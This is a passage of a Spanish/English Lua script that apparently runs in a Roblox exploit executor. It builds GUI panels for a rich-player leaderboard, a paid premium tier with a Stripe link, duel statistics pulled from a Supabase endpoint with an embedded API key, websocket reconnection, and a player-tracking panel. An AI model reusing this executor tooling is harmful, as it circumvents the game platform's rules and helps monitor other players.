			TextLabel5.ZIndex = 1000
			TextLabel5.Parent = Frame6

			return Frame
		end

		updateTopRichList = function()
			for _, child in ipairs(ScrollingFrame:GetChildren()) do
				if child:IsA("Frame") and child.Name ~= "MainLayout" and child.Name ~= "FramePadding" then
					child:Destroy()
				end
			end

			local wealthLeaderboard = t1.wealthLeaderboard

			if not wealthLeaderboard or #wealthLeaderboard == 0 then
				if t1.isWebSocketSupported and wsConnections.toprich then
					wealthLeaderboard = t1.wealthLeaderboard or {}
				else
					wealthLeaderboard = getTopRichFromAPI()
				end
			end

			local EmptyMessage = ScrollingFrame:FindFirstChild("EmptyMessage")

			if EmptyMessage then
				EmptyMessage:Destroy()
			end

			if wealthLeaderboard and #wealthLeaderboard ~= 0 then
				for i, v in ipairs(wealthLeaderboard) do
					if i <= 24 then
						createFrame(v, i, i)
					end
				end

				return
			end

			local TextLabel2 = Instance.new("TextLabel")

			TextLabel2.Name = "EmptyMessage"
			TextLabel2.Size = UDim2.new(1, 0, 0, 40)
			TextLabel2.Position = UDim2.new(0, 0, 0.5, -20)
			TextLabel2.AnchorPoint = Vector2.new(0, 0.5)
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Text = "No hay jugadores en el Top Rich"
			TextLabel2.TextColor3 = Color3.fromRGB(150, 150, 150)
			TextLabel2.TextSize = 11
			TextLabel2.Font = Enum.Font.Gotham
			TextLabel2.TextWrapped = true
			TextLabel2.ZIndex = 1000
			TextLabel2.Parent = ScrollingFrame
		end
		updateTopRichList()

		local u1380 = false
		local Position
		local Position2

		TextLabel.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 then
				u1380 = true
				Position = input.Position
				Position2 = t1.parent14.Position

				local connection = UserInputService.InputChanged:Connect(function(input2)
					if u1380 then
						if input2.UserInputType == Enum.UserInputType.MouseMovement then
							local v1384 = input2.Position - Position

							t1.parent14.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1384.X, Position2.Y.Scale, Position2.Y.Offset + v1384.Y)
						end
					end
				end)
				local connection2

				connection2 = UserInputService.InputEnded:Connect(function(input2)
					if input2.UserInputType == Enum.UserInputType.MouseButton1 then
						u1380 = false
						connection:Disconnect()
						connection2:Disconnect()
					end
				end)
			end
		end)
		t1.parent14.Destroying:Connect(function()
			t1.isLeaderboardOpen = false
			t1.parent14 = nil
		end)
	end
end

do
	createSideTab = function(p215)
		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0, 40, 0, 40)
		TextButton.Position = UDim2.new(1, -3, 0.25, -20)
		TextButton.Text = "👑 ⟩"
		TextButton.TextColor3 = Color3.fromRGB(0, 220, 255)
		TextButton.TextSize = 14
		TextButton.Font = Enum.Font.GothamBold
		TextButton.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
		TextButton.BackgroundTransparency = 0.15
		TextButton.BorderSizePixel = 1
		TextButton.BorderColor3 = Color3.fromRGB(0, 220, 255)
		TextButton.ZIndex = 1002
		TextButton.Parent = p215

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 8)
		UICorner.Parent = TextButton
		TextButton.MouseEnter:Connect(function()
			TweenService:Create(TextButton, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.05,
				BackgroundColor3 = Color3.fromRGB(50, 50, 50)
			}):Play()
		end)
		TextButton.MouseLeave:Connect(function()
			TweenService:Create(TextButton, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.15,
				BackgroundColor3 = Color3.fromRGB(30, 30, 30)
			}):Play()
		end)
		TextButton.MouseButton1Click:Connect(function()
			openTopRichWindow()
		end)

		return TextButton
	end
end

createSideTabVIP = function(p216)
	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 40, 0, 40)
	TextButton.Position = UDim2.new(1, -3, 0.5, -20)
	TextButton.Text = "VIP ⟩"
	TextButton.TextColor3 = Color3.fromRGB(255, 100, 255)
	TextButton.TextSize = 11
	TextButton.Font = Enum.Font.GothamBold
	TextButton.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
	TextButton.BackgroundTransparency = 0.15
	TextButton.BorderSizePixel = 1
	TextButton.BorderColor3 = Color3.fromRGB(255, 100, 255)
	TextButton.ZIndex = 1002
	TextButton.Parent = p216

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 8)
	UICorner.Parent = TextButton
	TextButton.MouseEnter:Connect(function()
		TweenService:Create(TextButton, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.05,
			BackgroundColor3 = Color3.fromRGB(50, 50, 50)
		}):Play()
	end)
	TextButton.MouseLeave:Connect(function()
		TweenService:Create(TextButton, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.15,
			BackgroundColor3 = Color3.fromRGB(30, 30, 30)
		}):Play()
	end)
	TextButton.MouseButton1Click:Connect(function()
		openVIPWindow()
	end)

	return TextButton
end
openVIPWindow = function()
	if t1.isMainMenuOpen then
		t1.isMainMenuOpen = false
		t1.parent16.Visible = false
	end

	if t1.isPvpFinderOpen and t1.parent11 then
		t1.parent11:Destroy()
		t1.parent11 = nil
		t1.isPvpFinderOpen = false
	end

	if t1.isTradeFinderOpen and t1.parent12 then
		t1.parent12:Destroy()
		t1.parent12 = nil
		t1.isTradeFinderOpen = false
	end

	if t1.isItemSelectionOpen and t1.parent13 then
		t1.parent13:Destroy()
		t1.parent13 = nil
		t1.isItemSelectionOpen = false
	end

	if t1.isLeaderboardOpen and t1.parent14 then
		t1.parent14:Destroy()
		t1.parent14 = nil
		t1.isLeaderboardOpen = false
	end

	if t1.isPremiumWindowOpen and t1.parent15 then
		t1.parent15:Destroy()
		t1.parent15 = nil
		t1.isPremiumWindowOpen = false

		return
	end

	t1.isPremiumWindowOpen = true
	t1.parent15 = Instance.new("Frame")
	t1.parent15.Size = UDim2.new(0, 280, 0, 350)
	t1.parent15.Position = UDim2.new(0.5, -140, 0.5, -175)
	t1.parent15.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	t1.parent15.BackgroundTransparency = 0.15
	t1.parent15.BorderSizePixel = 0
	t1.parent15.ZIndex = 1000
	t1.parent15.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = t1.parent15

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 45)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.Text = "💎 ZL PREMIUM 💎"
	TextLabel.TextColor3 = Color3.fromRGB(255, 100, 255)
	TextLabel.TextSize = 16
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 1001
	TextLabel.Parent = t1.parent15

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 25, 0, 25)
	TextButton.Position = UDim2.new(1, -30, 0, 10)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 1002
	TextButton.Parent = t1.parent15

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if t1.parent15 then
			t1.parent15:Destroy()
			t1.parent15 = nil
			t1.isPremiumWindowOpen = false
		end
	end)

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(0.9, 0, 0, 2)
	Frame.Position = UDim2.new(0.05, 0, 0, 50)
	Frame.BackgroundColor3 = Color3.fromRGB(255, 100, 255)
	Frame.BackgroundTransparency = 0.5
	Frame.BorderSizePixel = 0
	Frame.Parent = t1.parent15

	local Frame2 = Instance.new("Frame")

	Frame2.Size = UDim2.new(1, -20, 0, 180)
	Frame2.Position = UDim2.new(0, 10, 0, 60)
	Frame2.BackgroundTransparency = 1
	Frame2.Parent = t1.parent15

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 12)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = Frame2

	local TextLabel2 = Instance.new("TextLabel")

	TextLabel2.Size = UDim2.new(1, 0, 0, 35)
	TextLabel2.BackgroundTransparency = 1
	TextLabel2.Text = "Payment / Stripe / Month "
	TextLabel2.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextLabel2.TextSize = 12
	TextLabel2.Font = Enum.Font.GothamMedium
	TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel2.LayoutOrder = 1
	TextLabel2.ZIndex = 1000
	TextLabel2.Parent = Frame2

	local TextLabel3 = Instance.new("TextLabel")

	TextLabel3.Size = UDim2.new(1, 0, 0, 30)
	TextLabel3.BackgroundTransparency = 1
	TextLabel3.Text = "PURCHASE AND CLAIM"
	TextLabel3.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextLabel3.TextSize = 12
	TextLabel3.Font = Enum.Font.GothamMedium
	TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel3.LayoutOrder = 2
	TextLabel3.ZIndex = 1000
	TextLabel3.Parent = Frame2

	local TextLabel4 = Instance.new("TextLabel")

	TextLabel4.Size = UDim2.new(1, 0, 0, 30)
	TextLabel4.BackgroundTransparency = 1
	TextLabel4.Text = ""
	TextLabel4.Visible = false
	TextLabel4.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextLabel4.TextSize = 12
	TextLabel4.Font = Enum.Font.GothamMedium
	TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel4.LayoutOrder = 3
	TextLabel4.ZIndex = 1000
	TextLabel4.Parent = Frame2

	local TextLabel5 = Instance.new("TextLabel")

	TextLabel5.Size = UDim2.new(1, 0, 0, 30)
	TextLabel5.BackgroundTransparency = 1
	TextLabel5.Text = "+ enjoy"
	TextLabel5.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextLabel5.TextSize = 12
	TextLabel5.Font = Enum.Font.GothamMedium
	TextLabel5.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel5.LayoutOrder = 4
	TextLabel5.ZIndex = 1000
	TextLabel5.Parent = Frame2

	local Frame3 = Instance.new("Frame")

	Frame3.Size = UDim2.new(0.9, 0, 0, 1)
	Frame3.Position = UDim2.new(0.05, 0, 0, 260)
	Frame3.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
	Frame3.BorderSizePixel = 0
	Frame3.Parent = t1.parent15

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.8, 0, 0, 40)
	TextButton2.Position = UDim2.new(0.5, -112, 0, 280)
	TextButton2.Text = "BUY NOW"
	TextButton2.TextColor3 = Color3.new(1, 1, 1)
	TextButton2.TextSize = 14
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 1000
	TextButton2.Parent = t1.parent15

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 8)
	UICorner4.Parent = TextButton2
	TextButton2.MouseEnter:Connect(function()
		TweenService:Create(TextButton2, TweenInfo.new(0.2), {
			BackgroundColor3 = Color3.fromRGB(108, 121, 262)
		}):Play()
	end)
	TextButton2.MouseLeave:Connect(function()
		TweenService:Create(TextButton2, TweenInfo.new(0.2), {
			BackgroundColor3 = Color3.fromRGB(88, 101, 242)
		}):Play()
	end)
	TextButton2.MouseButton1Click:Connect(function()
		if setclipboard then
			setclipboard("https://buy.stripe.com/dRm3cx2xl6cYfM99uJ6sw0b")
			showNotification("🔗 Link Copiado", "link copiado al portapapeles", 3)
		elseif toclipboard then
			toclipboard("https://buy.stripe.com/dRm3cx2xl6cYfM99uJ6sw0b")
			showNotification("🔗 Link Copiado", "link copiado al portapapeles", 3)
		else
			showNotification("❌ Error", "Could not copiar el link", 2, true)
		end
	end)

	local u1405 = false
	local Position
	local Position2

	TextLabel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u1405 = true
			Position = input.Position
			Position2 = t1.parent15.Position

			local connection = UserInputService.InputChanged:Connect(function(input2)
				if u1405 and input2.UserInputType == Enum.UserInputType.MouseMovement then
					local v1409 = input2.Position - Position

					t1.parent15.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1409.X, Position2.Y.Scale, Position2.Y.Offset + v1409.Y)
				end
			end)
			local connection2

			connection2 = UserInputService.InputEnded:Connect(function(input2)
				if input2.UserInputType == Enum.UserInputType.MouseButton1 then
					u1405 = false
					connection:Disconnect()
					connection2:Disconnect()
				end
			end)
		end
	end)
	t1.parent15.Destroying:Connect(function()
		t1.isPremiumWindowOpen = false
		t1.parent15 = nil
	end)
end
t1.playerStatisticsCache = {}
t1.getPlayerDuelStatistics = function(p217)
	if not p217 or p217 == "" then
		return nil
	end

	if t1._blockOptionalPhoneHome ~= false then
		return nil
	end

	local v1411 = t1.playerStatisticsCache[p217]

	if v1411 and tick() - v1411.timestamp < 60 then
		return v1411.data
	end

	local ok, result = pcall(function()
		return request({
			Url = "https://mbpymdkvxncpwrpfxzkx.supabase.co/rest/v1/duel_stats" .. "?username=eq." .. p217,
			Method = "GET",
			Headers = {
				apikey = "sb_publishable_lLcR1AVcxE40aIF-Y4RLtQ_6xOGMa4k",
				Authorization = "Bearer sb_publishable_lLcR1AVcxE40aIF-Y4RLtQ_6xOGMa4k",
				["Content-Type"] = "application/json"
			}
		})
	end)

	if not ok or not result or result.StatusCode ~= 200 then
		return nil
	end

	local ok2, result2 = pcall(function()
		return HttpService:JSONDecode(result.Body)
	end)

	if not ok2 or not result2 or #result2 == 0 then
		return nil
	end

	t1.playerStatisticsCache[p217] = {
		data = result2[1],
		timestamp = tick()
	}

	return result2[1]
end
t1.formatPlayerDuelStatistics = function(p218)
	if not p218 then
		return nil
	end

	if p218.streak and p218.streak >= 5 then
		return string.format(" <font color=\"#00CCFF\">🔥 %d Racha</font>", p218.streak)
	end

	local wins = p218.wins or 0

	return string.format(" | <font color=\"#00FF00\">%dW</font>/<font color=\"#FF0000\"> %dL</font>", wins, p218.losses or 0)
end
task.spawn(function()
	while true do
		task.wait(300)

		for k, v in pairs(t1.playerStatisticsCache) do
			if tick() - v.timestamp > 60 then
				t1.playerStatisticsCache[k] = nil
			end
		end
	end
end)
t1.previousPlayerStatusUpdater = t1.updatePlayerStatusLabel
t1.updatePlayerStatusLabel = function(p219, p220, p221)
	t1.previousPlayerStatusUpdater(p219, p220, p221)

	if t1.parent11 and t1.parent11.Parent then
		task.spawn(function()
			local v1419 = t1.getPlayerDuelStatistics(p220)

			if v1419 and p219 and p219.Parent then
				local v1420 = t1.formatPlayerDuelStatistics(v1419)

				if v1420 then
					p219.RichText = true

					if not string.find(p219.Text, tostring(v1419.wins)) then
						local StatsLabel = p219.Parent:FindFirstChild("StatsLabel")

						if not StatsLabel then
							StatsLabel = p219:Clone()
							StatsLabel.Name = "StatsLabel"
							StatsLabel.Parent = p219.Parent
							StatsLabel.RichText = true
							StatsLabel.Position = UDim2.new(p219.Position.X.Scale, p219.Position.X.Offset, p219.Position.Y.Scale, p219.Position.Y.Offset + 20)
							StatsLabel.TextScaled = false
							StatsLabel.TextSize = math.floor(p219.TextSize * 0.9)
						end

						StatsLabel.Text = v1420
					end
				end
			end
		end)
	end
end
t1.reconnectAttempts = 0
t1.isReconnecting = false
t1.createConnectionStatusDisplay = function()
	t1.connectionStatus = Instance.new("Frame")
	t1.connectionStatus.Name = "ConnectionStatus"
	t1.connectionStatus.Size = UDim2.new(0, 140, 0, 26)
	t1.connectionStatus.Position = UDim2.new(1, -150, 0, 60)
	t1.connectionStatus.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
	t1.connectionStatus.BackgroundTransparency = 0.2
	t1.connectionStatus.BorderSizePixel = 0
	t1.connectionStatus.ZIndex = 2000
	t1.connectionStatus.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 6)
	UICorner.Parent = t1.connectionStatus

	local Frame = Instance.new("Frame")

	Frame.Name = "StatusDot"
	Frame.Size = UDim2.new(0, 8, 0, 8)
	Frame.Position = UDim2.new(0, 10, 0.5, -4)
	Frame.BackgroundColor3 = Color3.fromRGB(255, 183, 3)
	Frame.BorderSizePixel = 0
	Frame.ZIndex = 2001
	Frame.Parent = t1.connectionStatus

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(1, 0)
	UICorner2.Parent = Frame
	t1.statusLabel2 = Instance.new("TextLabel")
	t1.statusLabel2.Name = "StatusLabel"
	t1.statusLabel2.Size = UDim2.new(1, -28, 1, 0)
	t1.statusLabel2.Position = UDim2.new(0, 24, 0, 0)
	t1.statusLabel2.BackgroundTransparency = 1
	t1.statusLabel2.Text = "Connecting..."
	t1.statusLabel2.TextColor3 = Color3.fromRGB(200, 200, 200)
	t1.statusLabel2.TextSize = 11
	t1.statusLabel2.Font = Enum.Font.GothamMedium
	t1.statusLabel2.TextXAlignment = Enum.TextXAlignment.Left
	t1.statusLabel2.ZIndex = 2001
	t1.statusLabel2.Parent = t1.connectionStatus
	t1.reconnectBtn = Instance.new("TextButton")
	t1.reconnectBtn.Name = "ReconnectBtn"
	t1.reconnectBtn.Size = UDim2.new(0, 20, 0, 20)
	t1.reconnectBtn.Position = UDim2.new(1, -24, 0.5, -10)
	t1.reconnectBtn.Text = "↻"
	t1.reconnectBtn.TextSize = 12
	t1.reconnectBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	t1.reconnectBtn.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	t1.reconnectBtn.BorderSizePixel = 0
	t1.reconnectBtn.ZIndex = 2001
	t1.reconnectBtn.Visible = false
	t1.reconnectBtn.Parent = t1.connectionStatus

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 4)
	UICorner3.Parent = t1.reconnectBtn
	t1.reconnectBtn.MouseEnter:Connect(function()
		TweenService:Create(t1.reconnectBtn, TweenInfo.new(0.2), {
			BackgroundColor3 = Color3.fromRGB(255, 70, 85)
		}):Play()
	end)
	t1.reconnectBtn.MouseLeave:Connect(function()
		TweenService:Create(t1.reconnectBtn, TweenInfo.new(0.2), {
			BackgroundColor3 = Color3.fromRGB(220, 53, 69)
		}):Play()
	end)
	t1.reconnectBtn.MouseButton1Click:Connect(function()
		if t1.isReconnecting then
			showNotification("⚠️ Wait", "A reconnection is already in progress", 2)

			return
		end

		manualReconnect()
	end)

	return t1.connectionStatus
end
updateConnectionStatus = function(p222, p223, p224)
	if not t1.statusLabel2 then
		return
	end

	if p222 then
		t1.statusLabel2.Text = "BLOOM FINDER"
		t1.statusLabel2.TextColor3 = Color3.fromRGB(40, 167, 69)

		if t1.reconnectBtn then
			t1.reconnectBtn.Visible = false
		end

		t1.reconnectAttempts = 0
	else
		local text = "BLOOM FINDER"

		if p223 then
			text ..= " - " .. p223
		end

		t1.statusLabel2.Text = text
		t1.statusLabel2.TextColor3 = Color3.fromRGB(220, 53, 69)

		if p224 or p223 and string.find(string.lower(p223), "cerrado") then
			if t1.reconnectBtn then
				t1.reconnectBtn.Visible = true

				local v1427 = 3 - t1.reconnectAttempts

				if v1427 > 0 then
					t1.reconnectBtn.Text = "RECONNECT (" .. v1427 .. ")"
				else
					t1.reconnectBtn.Text = "RESET"
				end
			end
		elseif t1.reconnectBtn then
			t1.reconnectBtn.Visible = false
		end
	end
end
attemptReconnect = function()
	if t1.webSocketBlocked then
		return false
	end

	if t1._unloading and not t1.antiWebSocketEnabled then
		return false
	end

	if t1.isReconnecting then
		return false
	end

	local v1428 = t1.antiWebSocketEnabled == true
	local v1429 = v1428 and 9999 or 3

	if v1429 <= t1.reconnectAttempts then
		if not v1428 then
			updateConnectionStatus(false, "Max attempts reached. Click RECONNECT to reset.", true)
			showNotification("❌ Connection lost", "Could not reconnect after 3 attempts.\nPress RECONNECT to try again.", 5, true)

			return false
		end

		t1.reconnectAttempts = 0
	end

	t1.isReconnecting = true
	t1.reconnectAttempts += 1

	local v1430 = v1429 - t1.reconnectAttempts

	if v1428 then
		updateConnectionStatus(false, "Anti-WS reconnecting... (#" .. t1.reconnectAttempts .. ")", false)
	else
		updateConnectionStatus(false, "Reconnecting... (" .. t1.reconnectAttempts .. "/3)", false)
		showNotification("🔄 Reconnecting", "Attempt " .. t1.reconnectAttempts .. " of " .. 3 .. (v1430 > 0 and " (" .. v1430 .. " left)" or " - Last attempt"), 2)
	end

	if t1.socketConnection then
		pcall(function()
			if t1.socketConnection.Close then
				t1.socketConnection:Close()
			elseif t1.socketConnection.close then
				t1.socketConnection:close()
			end
		end)
		t1.socketConnection = nil
	end

	t1.isSocketConnected = false
	t1.isSocketAuthenticated = false
	task.wait(v1428 and 0.45 or 2)

	local v1431 = t1.connectSocket()

	t1.isReconnecting = false

	if v1431 then
		updateConnectionStatus(true)
		showNotification("✅ Reconnected", "Connection restored successfully", 3)

		return true
	end

	if t1.reconnectAttempts >= 3 then
		updateConnectionStatus(false, "Max reached. Click RECONNECT to reset.", true)

		if t1.reconnectBtn then
			t1.reconnectBtn.Text = "RESET"
		end
	else
		updateConnectionStatus(false, "Attempt failed. Remaining " .. 3 - t1.reconnectAttempts .. " attempts.", false)
	end

	return false
end
task.spawn(function()
	task.wait(1)
	t1.createConnectionStatusDisplay()
	t1.connectSocket()

	if t1.isWebSocketSupported then
		updateConnectionStatus(t1.isSocketConnected and t1.isSocketAuthenticated, nil, false)
	else
		updateConnectionStatus(false, "WebSocket not available", true)
		showNotification("⚠️ Error", "WebSocket not available. Update your executor.", 5, true)
	end
end)

do
	local fua8 = {
		scale = 1,
		mainVisible = false,
		tab = "duels",
		search = "",
		gui = nil,
		main = nil,
		scaleObj = nil,
		eBtn = nil,
		settingsOpen = false
	}

	t1.fua8 = fua8
	pcall(function()
		if t1.reloadGui then
			t1.reloadGui.Enabled = false
		end
	end)

	local function v1433()
		pcall(function()
			if not isfile or not readfile then
				return
			end

			if not isfile("ZL_Finder_Settings.json") then
				return
			end

			local json = readfile("ZL_Finder_Settings.json")
			local data = HttpService:JSONDecode(json)

			if type(data) ~= "table" then
				return
			end

			if tonumber(data.scale) then
				fua8.scale = math.clamp(tonumber(data.scale), 0.4, 1.35)
			end
		end)
	end
	local function v1436()
		pcall(function()
			if not writefile then
				return
			end

			writefile("ZL_Finder_Settings.json", HttpService:JSONEncode({
				scale = fua8.scale
			}))
		end)
	end

	v1433()

	local function v1437()
		if fua8.scaleObj then
			local CurrentCamera = workspace.CurrentCamera
			local ViewportSize = CurrentCamera and CurrentCamera.ViewportSize or Vector2.new(1280, 720)
			local Offset = fua8.main and fua8.main.Size.X.Offset or 372
			local Offset2 = fua8.main and fua8.main.Size.Y.Offset or 520

			fua8.scaleObj.Scale = math.min(fua8.scale, math.max(0.1, (ViewportSize.X - 24) / Offset), math.max(0.1, (ViewportSize.Y - 24) / Offset2))
		end
	end
	local function createUICorner(p225, p226)
		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, p226 or 10)
		UICorner.Parent = p225

		return UICorner
	end
	local function createUIStroke(p227, p228, p229)
		local UIStroke = Instance.new("UIStroke")

		UIStroke.Color = Color3.fromRGB(0, 210, 255)
		UIStroke.Thickness = p228 or 1.5
		UIStroke.Transparency = p229 or 0.25
		UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		UIStroke.Parent = p227

		return UIStroke
	end
	local function v1446(p230, p231)
		local u1447 = false
		local u1448 = false
		local Position
		local Position2

		p230.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 then
				u1447 = true
				u1448 = false
				Position = input.Position
				Position2 = p231.Position

				return
			elseif input.UserInputType == Enum.UserInputType.Touch then
				u1447 = true
				u1448 = false
				Position = input.Position
				Position2 = p231.Position
			end
		end)
		UserInputService.InputChanged:Connect(function(input)
			if not u1447 then
				return
			end

			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				local v1451 = input.Position - Position

				if v1451.Magnitude > 6 then
					u1448 = true
				end

				if u1448 then
					p231.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1451.X, Position2.Y.Scale, Position2.Y.Offset + v1451.Y)
				end
			end
		end)
		UserInputService.InputEnded:Connect(function(input)
			if not u1447 then
				return
			end

			if input.UserInputType == Enum.UserInputType.MouseButton1 then
				u1447 = false

				return
			elseif input.UserInputType == Enum.UserInputType.Touch then
				u1447 = false
			end
		end)
	end

	t1._trackGui = nil
	t1._trackToken = 0
	t1.openTrackPanel = function()
		if t1._trackGui and t1._trackGui.Parent then
			t1._trackToken = (t1._trackToken or 0) + 1
			pcall(function()
				t1._trackGui:Destroy()
			end)
			t1._trackGui = nil

			return
		end

		for _, v in ipairs({
			"FUA8PlayerLookup",
			"FUA8PlayersManager",
			"FUA8LiveChecker",
			"FUA8TrackPanel"
		}) do
			pcall(function()
				local v1454 = game:GetService("CoreGui"):FindFirstChild(v)

				if v1454 then
					v1454:Destroy()
				end
			end)
			pcall(function()
				if LocalPlayer and LocalPlayer:FindFirstChild("PlayerGui") then
					local v1455 = LocalPlayer.PlayerGui:FindFirstChild(v)

					if v1455 then
						v1455:Destroy()
					end
				end
			end)
		end

		local ScreenGui = Instance.new("ScreenGui")

		ScreenGui.Name = "FUA8TrackPanel"
		ScreenGui.ResetOnSpawn = false
		ScreenGui.IgnoreGuiInset = true
		ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		pcall(function()
			ScreenGui.Parent = game:GetService("CoreGui")
		end)

		if not ScreenGui.Parent and LocalPlayer then
			pcall(function()
				ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
			end)
		end

		t1._trackGui = ScreenGui
		t1._trackToken = (t1._trackToken or 0) + 1

		local _trackToken = t1._trackToken
		local Frame = Instance.new("Frame")

		Frame.Name = "Panel"
		Frame.Size = UDim2.new(0, 220, 0, 260)
		Frame.Position = UDim2.new(0, 16, 0.35, 0)
		Frame.BackgroundColor3 = Color3.fromRGB(7, 7, 8)
		Frame.BorderSizePixel = 0
		Frame.Active = true
		Frame.Parent = ScreenGui
		createUICorner(Frame, 12)
		createUIStroke(Frame, 1.6, 0.22)

		local Frame2 = Instance.new("Frame")

		Frame2.Size = UDim2.new(1, 0, 0, 30)
		Frame2.BackgroundTransparency = 1
		Frame2.Parent = Frame
		v1446(Frame2, Frame)

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(1, -70, 1, 0)
		TextLabel.Position = UDim2.new(0, 10, 0, 0)
		TextLabel.BackgroundTransparency = 1
		TextLabel.Text = "★ Track"
		TextLabel.TextColor3 = Color3.fromRGB(230, 200, 255)
		TextLabel.Font = Enum.Font.GothamBlack
		TextLabel.TextSize = 13
		TextLabel.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel.Parent = Frame2

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Name = "LiveCount"
		TextLabel2.Size = UDim2.new(0, 24, 0, 18)
		TextLabel2.Position = UDim2.new(1, -62, 0.5, -10)
		TextLabel2.BackgroundColor3 = Color3.fromRGB(90, 50, 150)
		TextLabel2.Text = "0"
		TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextSize = 11
		TextLabel2.Parent = Frame2
		createUICorner(TextLabel2, 5)

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0, 22, 0, 22)
		TextButton.Position = UDim2.new(1, -30, 0.5, -12)
		TextButton.BackgroundColor3 = Color3.fromRGB(140, 40, 45)
		TextButton.Text = "X"
		TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.Font = Enum.Font.GothamBold
		TextButton.TextSize = 12
		TextButton.Parent = Frame2
		createUICorner(TextButton, 6)
		TextButton.MouseButton1Click:Connect(function()
			t1._trackToken = _trackToken + 1
			ScreenGui:Destroy()
			t1._trackGui = nil
		end)

		local Frame3 = Instance.new("Frame")

		Frame3.Size = UDim2.new(1, -12, 0, 24)
		Frame3.Position = UDim2.new(0, 6, 0, 30)
		Frame3.BackgroundTransparency = 1
		Frame3.Parent = Frame

		local function createTextButton(p232, p233)
			local TextButton2 = Instance.new("TextButton")

			TextButton2.Size = UDim2.new(0.333, -4, 1, 0)
			TextButton2.Position = UDim2.new(p233, 0, 0, 0)
			TextButton2.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
			TextButton2.Text = p232
			TextButton2.TextColor3 = Color3.fromRGB(240, 235, 255)
			TextButton2.Font = Enum.Font.GothamBold
			TextButton2.TextSize = 11
			TextButton2.Parent = Frame3
			createUICorner(TextButton2, 6)

			return TextButton2
		end

		local Live = createTextButton("Live", 0)
		local Fav = createTextButton("Fav", 0.333)
		local Block = createTextButton("Block", 0.666)
		local Frame4 = Instance.new("Frame")

		Frame4.Size = UDim2.new(1, -12, 0, 24)
		Frame4.Position = UDim2.new(0, 6, 0, 56)
		Frame4.BackgroundTransparency = 1
		Frame4.Parent = Frame

		local TextBox = Instance.new("TextBox")

		TextBox.Size = UDim2.new(1, -58, 1, 0)
